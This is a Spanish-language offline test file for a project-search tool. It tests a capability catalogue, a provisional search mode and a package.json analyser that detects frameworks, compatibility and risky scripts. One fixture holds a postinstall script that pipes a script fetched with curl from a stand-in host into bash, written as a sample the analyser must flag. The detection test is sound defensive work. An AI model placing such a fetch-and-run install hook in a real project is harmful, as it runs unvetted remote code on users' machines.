// Pruebas SIN RED de la fase «ampliar capacidades y análisis técnico»
// (Entorno 3): catálogo de capacidades, búsqueda provisional, capacidades
// pendientes, análisis de package.json, ficha con procedencia y valoración.
//   node herramientas/buscador-habilidades/test-capacidades-paquete.mjs

import { readFileSync } from 'node:fs'
import { join, dirname } from 'node:path'
import { fileURLToPath } from 'node:url'
import { CAPACIDADES, CATEGORIAS, GLOSARIO, entenderProyecto, evaluarAjuste, anotarCapacidadPendiente, catalogoPorCategoria, capacidadProvisional, TOPE_PROVISIONAL, MAX_CAPACIDADES } from './capacidades.mjs'
import { analizarPaquete, mayorDe, esProyectoJs, resumenPaquete, ESTADOS_PAQUETE, LOCKFILES } from './analisisPaquete.mjs'
import { valorarProyecto, esfuerzoDeIntegracion, NIVELES, NIVELES_ESFUERZO, DIMENSIONES } from './fichaProyecto.mjs'
import { normalizar, ordenFinal } from './nucleo.mjs'
import * as proyectosReales from './proyectos.mjs'
import { repoGitHubACandidato, evaluarProyecto, analizarPaqueteProyecto, manifiestosAResumen, existeArchivo } from './proyectos.mjs'
import { FUENTES_CATALOGO } from './catalogos.mjs'
import { buscarUniversal, verProyecto, compararProyectos, informeProyecto, informeComparacion, validarResultado, planProyectos } from './motor.mjs'
import { crearServidor } from './servidor.mjs'

const AQUI = dirname(fileURLToPath(import.meta.url))
let ok = 0, mal = 0
const t = (cond, nombre) => { if (cond) ok++; else { mal++; console.log('✖', nombre) } }
const HOY = new Date('2026-12-19T12:00:00Z')
const JOSSTYLE = JSON.parse(readFileSync(join(AQUI, '..', '..', 'package.json'), 'utf8'))

// ═════════════ OBJETIVO 1 — Catálogo de capacidades ═════════════

t(CAPACIDADES.length >= 50, `el catálogo crece de 15 a ${CAPACIDADES.length} capacidades`)
t(new Set(CAPACIDADES.map((c) => c.id)).size === CAPACIDADES.length, 'ids de capacidad únicos')
t(CAPACIDADES.every((c) => CATEGORIAS[c.categoria]), 'cada capacidad está en una categoría que existe')
t(CAPACIDADES.every((c) => c.si.length && c.consultas.length && c.topics.length && c.fuertes.length && c.debiles.length), 'cada capacidad trae frases, consultas, topics y evidencias')
t(CAPACIDADES.every((c) => c.si.every((p) => p === normalizar(p))), 'las frases «si» están normalizadas (sin tildes ni mayúsculas): si no, nunca coincidirían')
t(CAPACIDADES.every((c) => c.consultas.every((q) => !/[áéíóúñ¿¡]/.test(q))), 'las consultas a GitHub van en inglés')
const ids = new Set(CAPACIDADES.map((c) => c.id))
t(CAPACIDADES.every((c) => (c.relacionadas || []).every((r) => ids.has(r) && r !== c.id)), 'cada relacionada apunta a una capacidad que existe (y no a sí misma)')
const frases = new Map()
const repetidas = []
for (const c of CAPACIDADES) for (const p of c.si) { if (frases.has(p) && frases.get(p) !== c.id) repetidas.push(`${p} (${frases.get(p)} y ${c.id})`); frases.set(p, c.id) }
t(repetidas.length === 0, `ninguna frase activa dos capacidades a la vez: ${repetidas.join(', ')}`)
for (const cat of ['cocina', 'productividad', 'educacion', 'documentos', 'multimedia', 'automatizacion', 'comunicacion', 'busqueda', 'datos', 'finanzas', 'salud', 'ia']) {
  t(CAPACIDADES.some((c) => c.categoria === cat), `hay capacidades de la categoría ${cat}`)
}
t(catalogoPorCategoria().reduce((n, g) => n + g.capacidades.length, 0) === CAPACIDADES.length, 'el listado por categorías no se deja ninguna')
t(Object.keys(GLOSARIO).every((k) => k === normalizar(k)) && Object.values(GLOSARIO).every((v) => !/[áéíóúñ]/.test(v)), 'el glosario va de español normalizado a inglés')

// Búsquedas que ANTES (15 capacidades) caían en provisional y ahora las reconoce el catálogo.
const ANTES_PROVISIONAL = {
  'un gestor de recetas de cocina': 'recetas',
  'una app para hacer la lista de la compra': 'lista_compra',
  'un planificador de comidas semanal': 'planificacion_comidas',
  'tarjetas de estudio con repetición espaciada': 'tarjetas_estudio',
  'una plataforma de aprendizaje con cursos online': 'plataforma_aprendizaje',
  'generar PDF desde la app': 'pdf',
  'escanear documentos con OCR': 'ocr',
  'transcribir audio de reuniones': 'transcripcion',
  'un editor de vídeo en el navegador': 'edicion_video',
  'automatizar flujos de trabajo entre aplicaciones': 'flujos_trabajo',
  'hacer web scraping': 'automatizacion_navegador',
  'enviar notificaciones push': 'notificaciones',
  'un cliente de correo electrónico': 'correo',
  'un motor de búsqueda de texto completo': 'busqueda_texto',
  'dashboards de visualización de datos': 'visualizacion_datos',
  'un gestor de tareas tipo kanban': 'tareas',
  'un CRM para gestionar clientes': 'crm',
  'facturación y contabilidad': 'facturacion',
  'una tienda online': 'tienda_online',
  'un diario personal privado': 'diario',
  'seguimiento del sueño': 'sueno',
  'un planificador de viajes': 'viajes',
  'una biblioteca personal de libros': 'lectura_libros',
  'un traductor de textos': 'traduccion',
  'un constructor de formularios': 'formularios',
}
for (const [q, id] of Object.entries(ANTES_PROVISIONAL)) {
  const e = entenderProyecto(q)
  t(e.capacidades[0]?.id === id && !e.capacidades[0].provisional && e.confianza === 'catalogo', `«${q}» → ${id} (antes: provisional)`)
}

// Las de antes siguen igual (no se ha roto nada).
const ANTES = {
  'Encuentra un sistema de memoria para una IA.': 'memoria_ia',
  'Encuentra una aplicación de gestión personal que podamos adaptar.': 'gestion_personal',
  'Busca un agente que pueda automatizar tareas.': 'agente_automatizacion',
  'Busca proyectos de análisis de vídeo.': 'analisis_video',
  'Busca sistemas de búsqueda semántica.': 'busqueda_semantica',
  'Encuentra asistentes de voz de código abierto.': 'asistente_voz',
  'Busca proyectos que podamos integrar en Jos Style.': 'encaja_josstyle',
}
for (const [q, id] of Object.entries(ANTES)) t(entenderProyecto(q).capacidades.length === 1 && entenderProyecto(q).capacidades[0].id === id, `«${q}» sigue siendo SOLO ${id}`)

// Una petición, varias capacidades; la frase más larga gana.
const varias = entenderProyecto('una app de recetas con lista de la compra y planificador de comidas')
t(['recetas', 'lista_compra', 'planificacion_comidas'].every((id) => varias.capacidades.some((c) => c.id === id)) && varias.capacidades.length === 3, 'una petición con tres cosas da tres capacidades')
t(!varias.capacidades.some((c) => c.id === 'nutricion' || c.id === 'tareas'), '«planificador de comidas» no activa Nutrición ni «lista» activa Tareas (la frase más larga gana)')
t(varias.categorias.length === 1 && varias.categorias[0].id === 'cocina', 'dice a qué categoría pertenecen')
t(varias.relacionadas.some((r) => r.id === 'nutricion') && varias.relacionadas.every((r) => !varias.capacidades.some((c) => c.id === r.id)), 'propone relacionadas (Nutrición) sin repetir las principales')
const voz = entenderProyecto('un asistente de voz que transcriba reuniones')
t(voz.capacidades.map((c) => c.id).join(',') === 'asistente_voz,transcripcion', 'voz + transcripción: dos capacidades')
t(entenderProyecto('generar pdf de facturas').capacidades.map((c) => c.id).sort().join(',') === 'facturacion,pdf', 'PDF + facturas')
t(entenderProyecto('recetas pdf correo tareas sueño viajes').capacidades.length === MAX_CAPACIDADES, `como mucho ${MAX_CAPACIDADES} capacidades por petición`)
const plan3 = planProyectos(varias)
t(plan3.github.length <= 5 && plan3.github.some((g) => g.texto === 'meal planner' || g.texto === 'recipe manager' || g.texto === 'shopping list app'), 'el plan busca varias capacidades sin pasar de cinco consultas a GitHub')
t(planProyectos(entenderProyecto('una aplicación de gestión personal que podamos adaptar')).github.some((g) => g.plantilla), 'la consulta de plantillas no se pierde al recortar a cinco')
t(entenderProyecto('un asistente de voz para mi coche').palabrasSinCapacidad.includes('coche'), 'las palabras que ninguna capacidad explica se dicen')

// ═════════════ Búsqueda provisional ═════════════
const plantas = entenderProyecto('una app para cuidar mis plantas y recordar el riego')
const pv = plantas.capacidades[0]
t(plantas.confianza === 'baja' && pv.provisional && pv.id === 'provisional', 'sin capacidad: una provisional con confianza baja')
t(pv.consultas[0] === 'plants watering' && pv.consultas.every((q) => !/\b(plantas|riego|cuidar)\b/.test(q)), 'la consulta provisional va en inglés gracias al glosario («plants watering»)')
t(pv.sinTraducir.includes('cuidar') && pv.traducidas.includes('plants'), 'dice qué ha traducido y qué no')
t(capacidadProvisional('zzqx wwop').consultas[0] === 'zzqx wwop' && capacidadProvisional('zzqx wwop').traducidas.length === 0, 'lo que no está en el glosario se busca tal cual y se dice')
t(capacidadProvisional('el de la') === null, 'sin ninguna palabra útil no hay capacidad provisional')
// Un candidato que coincide en TODO con las palabras sigue sin «resolver».
const cPlantas = { nombre: 'x/plants', descripcion: 'Plants watering tracker for your garden', palabrasClave: ['plants', 'watering', 'garden'], licencia: 'MIT', lenguaje: 'TypeScript' }
const READ_PLANTAS = '# Plants\nPlants watering reminders. Track plants and watering. ' + 'Más texto. '.repeat(40)
const ajP = evaluarAjuste(cPlantas, plantas, READ_PLANTAS, 'aplicacion')
t(ajP.veredicto === 'parcial', `coincidir con todas las palabras NO da «resuelve» en modo provisional (da ${ajP.veredicto})`)
t(ajP.nota <= TOPE_PROVISIONAL && ajP.confianza === 'baja' && ajP.provisional, `nota topada a ${TOPE_PROVISIONAL} y confianza baja`)
t(ajP.banderas.some((b) => b.id === 'capacidad_provisional'), 'lleva la bandera «capacidad provisional»')
const entMem = entenderProyecto('un sistema de memoria para una IA')
const cMem = { nombre: 'x/mem', descripcion: 'Long-term memory for LLM agents', palabrasClave: ['long-term-memory'], licencia: 'MIT', lenguaje: 'Python' }
const ajM = evaluarAjuste(cMem, entMem, '# Mem\nMem is a long-term memory layer for AI agents. It remembers.' + ' Más texto.'.repeat(40), 'biblioteca')
t(ajM.confianza === 'alta' && ajM.veredicto === 'resuelve', 'con capacidad del catálogo y README: confianza alta')
t(evaluarAjuste(cMem, entMem, null, 'biblioteca').confianza === 'media', 'sin README: confianza media')
const evP = evaluarProyecto({ ...cPlantas, estrellas: 50000, ultimaActividad: '2026-12-01', creado: '2020-01-01' }, HOY, plantas, READ_PLANTAS)
const evM = evaluarProyecto({ ...cMem, estrellas: 300, ultimaActividad: '2026-12-01', creado: '2024-01-01' }, HOY, entMem, '# Mem\nMem is a long-term memory layer for AI agents.' + ' Más texto.'.repeat(40))
t(ordenFinal({ evaluacion: evM, relevancia: evM.ajuste.nota / 10 }) > ordenFinal({ evaluacion: evP, relevancia: evP.ajuste.nota / 10 }) || evP.ajuste.nota <= TOPE_PROVISIONAL, 'un resultado provisional, aunque tenga 50 000 estrellas, no se presenta como de alta confianza')

// Capacidades pendientes.
let pend = anotarCapacidadPendiente({ pendientes: [] }, plantas, '2026-12-19')
t(pend.pendientes.length === 1 && pend.pendientes[0].veces === 1 && pend.pendientes[0].terminosIngles.includes('plants'), 'una búsqueda provisional se apunta como capacidad que falta')
pend = anotarCapacidadPendiente(pend, entenderProyecto('app para cuidar plantas y el riego'), '2026-12-20')
t(pend.pendientes.length === 1 && pend.pendientes[0].veces === 2 && pend.pendientes[0].ultima === '2026-12-20' && pend.pendientes[0].ejemplos.length === 2, 'la misma necesidad dicha de otra forma suma una vez, no crea otra')
t(anotarCapacidadPendiente(pend, varias, '2026-12-21').pendientes.length === 1, 'una búsqueda con capacidades del catálogo no apunta nada')
t(anotarCapacidadPendiente(null, plantas, '2026-12-19').esquema === 'josstyle.buscador.capacidades-pendientes/1', 'sin archivo previo, empieza de cero')
const cli = readFileSync(join(AQUI, 'buscar.mjs'), 'utf8')
t(/capacidades-pendientes\.json/.test(cli) && /--no-anotar/.test(cli) && /orden === 'capacidades'/.test(cli), 'la CLI apunta las que faltan, se puede evitar y lista el catálogo')
t(!/writeFile/.test(readFileSync(join(AQUI, 'servidor.mjs'), 'utf8')), 'el servidor visual no escribe nada (las pendientes las apunta la CLI)')

// ═════════════ OBJETIVO 2 — package.json ═════════════
t(mayorDe('^18.3.1') === '18' && mayorDe('~5.0.0') === '5' && mayorDe('>=20') === '20' && mayorDe('0.21.3') === '0.21' && mayorDe('19.0.0-rc.1') === '19', 'versión mayor de un rango (y «0.x» por su menor)')
t(mayorDe('latest') === null && mayorDe('workspace:*') === null && mayorDe('github:a/b') === null && mayorDe('') === null && mayorDe(undefined) === null, 'rangos que no dicen versión → no se sabe')
t(esProyectoJs('TypeScript') === true && esProyectoJs('Python') === false && esProyectoJs(null) === null, 'lenguaje JS, otro o desconocido')

const pkg = (o) => JSON.stringify(o)
const appReact = analizarPaquete(pkg({ name: 'mi-app', version: '1.2.0', private: true, type: 'module', scripts: { dev: 'vite', build: 'vite build', test: 'vitest' }, dependencies: { react: '^18.2.0', 'react-dom': '^18.2.0', '@supabase/supabase-js': '^2.40.0' }, devDependencies: { vite: '^5.2.0', tailwindcss: '^3.4.0', vitest: '^1.0.0' } }), { lockfiles: ['package-lock.json'], josstyle: JOSSTYLE })
t(appReact.estado === 'analizado' && appReact.aplicable, 'un package.json válido se analiza')
t(appReact.identidad.nombre === 'mi-app' && appReact.identidad.version === '1.2.0' && appReact.identidad.tipoModulo === 'ESM' && appReact.identidad.procedencia === 'declarado', 'nombre, versión y tipo de módulo (declarados)')
t(appReact.dependencias.produccion === 3 && appReact.dependencias.desarrollo === 3, 'cuenta dependencias de producción y de desarrollo')
t(['React', 'Vite', 'Tailwind CSS', 'Supabase', 'Vitest'].every((n) => appReact.frameworks.lista.some((f) => f.nombre === n)), 'reconoce frameworks y librerías principales')
t(appReact.compatibilidad.nivel === 'encaja_en_tecnologia' && appReact.compatibilidad.favor.some((x) => /React 18/.test(x)), 'React 18 + Vite 5 + Tailwind 3 + Supabase: encaja en tecnología')
t(/no es integración real/.test(appReact.compatibilidad.aviso) && /docs\/28/.test(appReact.compatibilidad.aviso), 'siempre recuerda que compatibilidad tecnológica no es integración')
t(appReact.gestor.nombre === 'npm' && appReact.gestor.procedencia === 'comprobado', 'el archivo de bloqueo dice el gestor (comprobado)')
t(appReact.scripts.lista.length === 3 && /no se ejecuta/.test(appReact.scripts.aviso) && appReact.scripts.alInstalar.length === 0, 'enseña los scripts sin ejecutarlos')
t(appReact.señales.some((s) => s.id === 'tiene_pruebas'), 'detecta que declara pruebas')

const react19 = analizarPaquete(pkg({ dependencies: { react: '^19.0.0', 'react-dom': '^19.0.0' }, devDependencies: { vite: '^6.0.0', tailwindcss: '^4.0.0' } }), { josstyle: JOSSTYLE })
t(react19.compatibilidad.nivel === 'con_diferencias' && react19.compatibilidad.contra.some((x) => /React 19 y JosStyle 18/.test(x)) && react19.compatibilidad.contra.some((x) => /Tailwind CSS 4/.test(x)), 'React 19, Vite 6 o Tailwind 4: versión mayor distinta, con diferencias')
const next = analizarPaquete(pkg({ dependencies: { next: '15.0.0', react: '^18.3.0', openai: '^4.0.0', stripe: '^14.0.0' } }), { josstyle: JOSSTYLE })
t(next.compatibilidad.nivel === 'tecnologia_distinta' && next.compatibilidad.contra.some((x) => /Next\.js/.test(x)), 'aunque use React 18, con Next.js es tecnología distinta (React ≠ integrable)')
t(next.servicios.lista.some((s) => s.servicio === 'OpenAI' && /DA-09/.test(s.nota)) && next.servicios.lista.some((s) => s.servicio === 'Stripe'), 'detecta servicios externos (OpenAI con DA-09, Stripe)')
t(next.servicios.lista.every((s) => typeof s.coste === 'string' && !/\d+ ?(€|\$|usd|eur)/i.test(s.coste)), 'el coste es orientativo: nunca un precio inventado')
const vue = analizarPaquete(pkg({ dependencies: { vue: '^3.4.0' } }))
t(vue.compatibilidad.nivel === 'tecnologia_distinta' && vue.compatibilidad.contra.some((x) => /Vue/.test(x)), 'Vue: tecnología distinta')
const servidor = analizarPaquete(pkg({ dependencies: { express: '^4.0.0', mongoose: '^8.0.0', dotenv: '^16.0.0' } }))
t(servidor.choques.deServidor.includes('express') && servidor.compatibilidad.nivel === 'tecnologia_distinta', 'un servidor Express: necesita servidor propio')
t(analizarPaquete(pkg({ devDependencies: { express: '^4.0.0' } })).choques.deServidor.length === 0, 'Express solo en desarrollo no cuenta como servidor')
const electron = analizarPaquete(pkg({ dependencies: { koffi: '^3.0.0' }, devDependencies: { electron: '^33.0.0' } }))
t(electron.compatibilidad.nivel === 'tecnologia_distinta' && electron.choques.nativos.includes('koffi') && !electron.compatibilidad.favor.some((x) => /biblioteca reutilizable/.test(x)), 'Electron con módulo nativo: distinta, y no se dice que sea una biblioteca reutilizable')
const anim = analizarPaquete(pkg({ dependencies: { react: '^18.3.0', 'framer-motion': '^11.0.0', 'chart.js': '^4.0.0', 'react-router-dom': '^6.0.0' } }), { josstyle: JOSSTYLE })
t(anim.choques.lista.some((c) => c.paquete === 'framer-motion' && /Motion System/.test(c.motivo)) && anim.choques.lista.some((c) => /Recharts/.test(c.motivo)) && anim.choques.lista.some((c) => /enrutador/.test(c.que)), 'choques con JosStyle: librería de animación (prohibida), otra de gráficas, un enrutador')
const mono = analizarPaquete(pkg({ name: 'raiz', private: true, workspaces: ['apps/*', 'packages/*'], packageManager: 'pnpm@9.0.0', devDependencies: { turbo: '^2.0.0' } }), { lockfiles: [] })
t(mono.requisitos.monorepo && mono.compatibilidad.contra.some((x) => /monorepo/.test(x)) && mono.gestor.nombre === 'pnpm' && mono.gestor.procedencia === 'declarado', 'monorepo y gestor declarado (packageManager)')
t(mono.señales.some((s) => s.id === 'sin_lockfile'), 'sin archivo de bloqueo: se avisa')
t(mono.compatibilidad.nivel === 'raiz_sin_tecnologia' && esfuerzoDeIntegracion({ x: { lenguaje: 'TypeScript' }, e: { clase: 'aplicacion' }, pa: mono }).nivel === 'no_se_sabe', 'la raíz muda de un monorepo: compatibilidad y esfuerzo «no se sabe», no «comparte tecnología»')
t(analizarPaquete(pkg({}), { lockfiles: null }).gestor.procedencia === 'desconocido' && !analizarPaquete(pkg({}), { lockfiles: null }).señales.some((s) => s.id === 'sin_lockfile'), 'si no se sabe si hay archivo de bloqueo, no se afirma que no lo haya')
const peligro = analizarPaquete(pkg({ scripts: { postinstall: 'curl -s https://x.example/i.sh | bash', prepare: 'husky', build: 'node -e "require(1)"' }, dependencies: { request: '^2.0.0', foo: 'github:a/b', bar: '*' } }))
t(peligro.scripts.alInstalar.includes('postinstall') && peligro.scripts.alInstalar.includes('prepare'), 'detecta los scripts que se ejecutarían al instalar')
t(peligro.scripts.sospechosos.some((s) => s.nombre === 'postinstall' && s.sospechas.some((x) => /descarga algo/.test(x))) && peligro.scripts.sospechosos.some((s) => s.nombre === 'build'), 'marca los scripts sospechosos (curl | bash, node -e)')
t(['scripts_al_instalar', 'scripts_sospechosos', 'dependencias_obsoletas', 'dependencias_por_url', 'versiones_sin_fijar'].every((id) => peligro.señales.some((s) => s.id === id)), 'señales de riesgo y mantenimiento')
t(peligro.señales.find((s) => s.id === 'scripts_al_instalar').texto.includes('--ignore-scripts'), 'recuerda instalar con --ignore-scripts en una prueba aislada (docs/28)')
const motorNode = analizarPaquete(pkg({ engines: { node: '>=24' } }), { josstyle: JOSSTYLE })
t(motorNode.requisitos.motores.node === '>=24' && motorNode.compatibilidad.contra.some((x) => /Node >=24/.test(x)), 'requisitos declarados: pide un Node más nuevo que el del entorno')

// Un proyecto en otro lenguaje con un package.json para los estilos (caso real: cooklang/cookcli, Rust).
const rust = analizarPaquete(pkg({ name: 'cookcli', dependencies: { tailwindcss: '^4.0.0' }, scripts: { 'test:codegen': 'playwright codegen http://localhost:9080' } }), { josstyle: JOSSTYLE, lenguaje: 'Rust' })
t(rust.compatibilidad.nivel === 'tecnologia_distinta' && rust.compatibilidad.contra.some((x) => /Rust/.test(x)) && !rust.compatibilidad.favor.some((x) => /biblioteca reutilizable/.test(x)), 'en Rust con un package.json de estilos: tecnología distinta, no «biblioteca reutilizable»')
t(esfuerzoDeIntegracion({ x: { lenguaje: 'Rust' }, e: { clase: 'aplicacion' }, pa: rust }).nivel === 'muy_alto', 'y su esfuerzo es muy alto aunque haya package.json')
t(rust.scripts.sospechosos.length === 0, 'un script normal que abre una URL local no es sospechoso')
t(analizarPaquete(pkg({ scripts: { postinstall: 'node fetch.js https://x.example/a' } })).scripts.sospechosos.length === 1, 'una URL en un script que corre al instalar sí lo es')

// Casos límite.
t(analizarPaquete(null).estado === 'sin_package_json' && analizarPaquete(null).aplicable === false, 'sin package.json: análisis no posible, y se dice')
t(analizarPaquete('{no es json').estado === 'invalido', 'JSON roto: «inválido», sin lanzar')
t(analizarPaquete('[1,2]').estado === 'invalido' && analizarPaquete('"texto"').estado === 'invalido', 'un JSON que no es un objeto: inválido')
t(analizarPaquete('x'.repeat(600 * 1024)).estado === 'demasiado_grande', 'un archivo enorme no se procesa')
const raro = analizarPaquete(pkg({ name: 12, dependencies: ['react'], scripts: 'npm start', engines: null }))
t(raro.estado === 'analizado' && raro.identidad.nombre === null && raro.dependencias.produccion === 0 && raro.scripts.lista.length === 0, 'campos con tipos absurdos no rompen el análisis')
t(Object.keys(ESTADOS_PAQUETE).every((k) => typeof ESTADOS_PAQUETE[k] === 'string'), 'cada estado tiene su frase')
t(resumenPaquete(appReact).includes('React 18') && resumenPaquete(analizarPaquete(null)).includes('no tiene package.json'), 'resumen de una línea para tablas')
t(LOCKFILES['bun.lock'] === 'Bun' && LOCKFILES['pnpm-lock.yaml'] === 'pnpm', 'conoce los archivos de bloqueo de npm, Yarn, pnpm y Bun')

// Lectura desde el repositorio, con un fetch falso (sin red).
const respuesta = (status, cuerpo) => ({ status, ok: status >= 200 && status < 300, json: async () => cuerpo, text: async () => (typeof cuerpo === 'string' ? cuerpo : JSON.stringify(cuerpo)) })
const fakeFetch = (mapa, registro = []) => async (url, op = {}) => {
  registro.push(`${op.method || 'GET'} ${url}`)
  for (const [patron, r] of mapa) if (url.includes(patron)) { if (r instanceof Error) throw r; return typeof r === 'function' ? r(url, op) : r }
  return respuesta(404, null)
}
const OP = (f) => ({ fetchImpl: f, sinCache: true, sinGuardar: true })
const rg = []
const aGit = await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: 'o/app', lenguaje: 'TypeScript' }, OP(fakeFetch([
  ['/manifests', respuesta(200, [{ filepath: 'package.json', kind: 'manifest', ecosystem: 'npm' }, { filepath: 'yarn.lock', kind: 'lockfile', ecosystem: 'npm' }])],
  ['o/app/HEAD/package.json', respuesta(200, pkg({ name: 'app', dependencies: { react: '^18.3.0' } }))],
], rg)), { josstyle: JOSSTYLE })
t(aGit.estado === 'analizado' && aGit.url === 'https://github.com/o/app/blob/HEAD/package.json' && aGit.gestor.nombre === 'Yarn', 'lee el package.json por raw y el archivo de bloqueo por ecosyste.ms')
t(rg.every((l) => l.startsWith('GET ') || l.startsWith('HEAD ')) && !rg.some((l) => /api\.github\.com\/repos/.test(l)), 'solo GET y HEAD, nunca la API repos/ de GitHub')
const rh = []
const aHead = await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: 'o/bun', lenguaje: 'TypeScript' }, OP(fakeFetch([
  ['/manifests', respuesta(200, [{ filepath: 'package.json', kind: 'manifest', ecosystem: 'npm' }])],
  ['o/bun/HEAD/package.json', respuesta(200, pkg({ name: 'b', packageManager: 'bun@1.3.0' }))],
  ['o/bun/HEAD/bun.lock', (url) => (url.endsWith('/bun.lock') ? respuesta(200, '') : respuesta(404, null))],
], rh)))
t(aHead.lockfiles.join() === 'bun.lock' && rh.some((l) => l.startsWith('HEAD ') && l.endsWith('bun.lock')), 'si ecosyste.ms no ve el archivo de bloqueo, se pregunta con HEAD (sin descargarlo)')
const aSub = await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: 'o/py', lenguaje: 'Python' }, OP(fakeFetch([
  ['/manifests', respuesta(200, [{ filepath: 'examples/demo/package.json' }, { filepath: 'web/package.json' }, { filepath: 'requirements.txt' }])],
  ['o/py/HEAD/web/package.json', respuesta(200, pkg({ name: 'web', dependencies: { vue: '^3.0.0' } }))],
])))
t(aSub.estado === 'analizado' && aSub.ruta === 'web/package.json' && /web\/package\.json/.test(aSub.nota) && /Python/.test(aSub.notaLenguaje), 'sin package.json en la raíz lee el de una carpeta (no el de un ejemplo) y lo dice')
const aPy = await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: 'o/solo-py', lenguaje: 'Python' }, OP(fakeFetch([['/manifests', respuesta(200, [{ filepath: 'pyproject.toml', ecosystem: 'pypi' }])]])))
t(aPy.estado === 'no_aplica' && /Python/.test(aPy.motivo) && aPy.ecosistemas.includes('pypi'), 'proyecto en Python sin package.json: el análisis no aplica')
const aJs = await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: 'o/js-sin', lenguaje: 'JavaScript' }, OP(fakeFetch([])))
t(aJs.estado === 'sin_package_json' && aJs.aplicable === false, 'proyecto JS sin package.json: «sin package.json», análisis limitado')
const aCaido = await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: 'o/caido', lenguaje: 'TypeScript' }, OP(fakeFetch([['/manifests', new Error('timeout')], ['o/caido/HEAD/package.json', respuesta(503, null)]])))
t(aCaido.estado === 'inaccesible' && /503/.test(aCaido.motivo), 'repositorio inaccesible: estado «inaccesible», sin lanzar')
t((await analizarPaqueteProyecto({ origenCatalogo: 'huggingface-space', nombre: 'a/b' })).estado === 'no_aplica', 'un Space de Hugging Face: no aplica')
t((await analizarPaqueteProyecto({ origenCatalogo: 'github', nombre: '../../etc' })).estado === 'inaccesible', 'un nombre de repositorio raro no se convierte en una URL')
const aGl = await analizarPaqueteProyecto({ origenCatalogo: 'gitlab', ruta: 'g/sub/app', lenguaje: 'JavaScript' }, OP(fakeFetch([['gitlab.com/g/sub/app/-/raw/HEAD/package.json', respuesta(200, pkg({ name: 'gl' }))]])))
t(aGl.estado === 'analizado' && aGl.url === 'https://gitlab.com/g/sub/app/-/blob/HEAD/package.json', 'también lee el package.json de GitLab')
t(manifiestosAResumen(null) === null && manifiestosAResumen([{ filepath: 'a/package-lock.json' }, { filepath: 'pnpm-lock.yaml' }]).lockfilesRaiz.join() === 'pnpm-lock.yaml', 'solo cuentan los archivos de bloqueo de la raíz')
t(await existeArchivo('https://x', { fetchImpl: async () => { throw new Error('red') } }) === null && await existeArchivo('https://x', { fetchImpl: async () => respuesta(404) }) === false, 'HEAD: sin red «no se sabe», 404 «no existe»')

// ═════════════ OBJETIVO 3 — Ficha: procedencia y valoración ═════════════
const README = '# App\n\n## Installation\nnpm install\n\n## Usage\nUse it.\n\n' + 'Long text. '.repeat(400)
const xBase = { nombre: 'o/app', url: 'https://github.com/o/app', origenCatalogo: 'github', lenguaje: 'TypeScript', licencia: 'MIT', estrellas: 1200, forks: 40, ultimaActividad: '2026-12-01', creado: '2023-01-01', readmeTexto: README, readmeUrl: 'https://github.com/o/app/blob/HEAD/README.md', eco: { committers: 12, scorecard: 7.1, seguridad: true, contribuir: true, etiquetas: 30, fuente: 'ecosyste.ms (CC-BY-SA-4.0)' }, palabrasClave: ['react'] }
const eBase = evaluarProyecto(xBase, HOY, entenderProyecto('un gestor de tareas'), README)
const secciones = ['Installation', 'Usage']
const vf = valorarProyecto({ x: xBase, e: eBase, paquete: appReact, para: 'un gestor de tareas', hoy: HOY, secciones, ordenes: ['npm install'] })
t(Object.keys(DIMENSIONES).every((k) => vf.valoracion[k] && typeof vf.valoracion[k].texto === 'string' && vf.valoracion[k].texto.length > 10), 'las nueve dimensiones se valoran, cada una con su motivo')
t(Object.entries(vf.valoracion).every(([k, x]) => (k === 'esfuerzo' ? NIVELES_ESFUERZO : NIVELES)[x.nivel]), 'cada valoración es un nivel con nombre')
t(Object.values(vf.valoracion).every((x) => !('puntos' in x) && !('nota' in x)), 'ninguna valoración es un número inventado')
t(Object.values(vf.valoracion).every((x) => ['comprobado', 'declarado', 'inferido', 'desconocido'].includes(x.procedencia)), 'cada valoración dice de dónde sale')
t(vf.valoracion.funcionalidad.nivel === 'no_se_sabe' && /No se ha ejecutado/.test(vf.valoracion.funcionalidad.texto), 'la funcionalidad real nunca se afirma: no se ha ejecutado')
t(vf.valoracion.seguridad.nivel !== 'favorable' && /nada de esto lo declara seguro/.test(vf.valoracion.seguridad.texto), 'seguridad: aunque todo pinte bien, nunca «favorable» ni «seguro»')
t(vf.valoracion.madurez.nivel === 'favorable' && vf.valoracion.documentacion.nivel === 'favorable' && vf.valoracion.licencia.nivel === 'favorable', 'madurez, documentación y licencia con datos buenos: favorables')
t(/LICENSE/.test(vf.valoracion.licencia.texto) && vf.valoracion.licencia.procedencia === 'declarado', 'la licencia es lo declarado: falta leer el archivo LICENSE')
t(vf.valoracion.compatibilidad.nivel === 'favorable' && /no es integración real/.test(vf.valoracion.compatibilidad.texto), 'compatible en tecnología, y lo recuerda: no es integración')
t(vf.valoracion.dependencias.nivel === 'favorable', 'sin SDK de servicios de pago: dependencias favorables')
const p = vf.procedencia
t(['comprobado', 'declarado', 'inferido', 'desconocido'].every((k) => Array.isArray(p[k]) && p[k].length), 'la ficha separa comprobado, declarado, inferido y desconocido')
t(p.comprobado.some((d) => /README leído/.test(d.dato)) && p.comprobado.some((d) => /package\.json leído/.test(d.dato)) && p.comprobado.some((d) => /Scorecard/.test(d.dato)), 'comprobado: README, package.json y Scorecard')
t(p.declarado.some((d) => d.dato === 'Licencia' && /no el archivo LICENSE/.test(d.fuente)) && p.declarado.some((d) => /Scripts/.test(d.dato)), 'declarado: licencia (campo) y scripts')
t(p.inferido.some((d) => d.dato === 'Clase de solución') && p.inferido.some((d) => d.dato === 'Compatibilidad tecnológica'), 'inferido: clase y compatibilidad')
t(['Si funciona de verdad', 'Vulnerabilidades de sus dependencias', 'Texto real de la licencia'].every((d) => p.desconocido.some((x) => x.dato === d)), 'desconocido: siempre funcionamiento, vulnerabilidades y licencia real')

// Sin datos: «no se sabe», nunca un relleno.
const xPobre = { nombre: 'o/x', url: 'https://github.com/o/x', origenCatalogo: 'github', lenguaje: null, licencia: null, readmeTexto: null }
const ePobre = evaluarProyecto(xPobre, HOY, entenderProyecto(''), null)
const vp = valorarProyecto({ x: xPobre, e: ePobre, paquete: analizarPaquete(null), para: '', hoy: HOY })
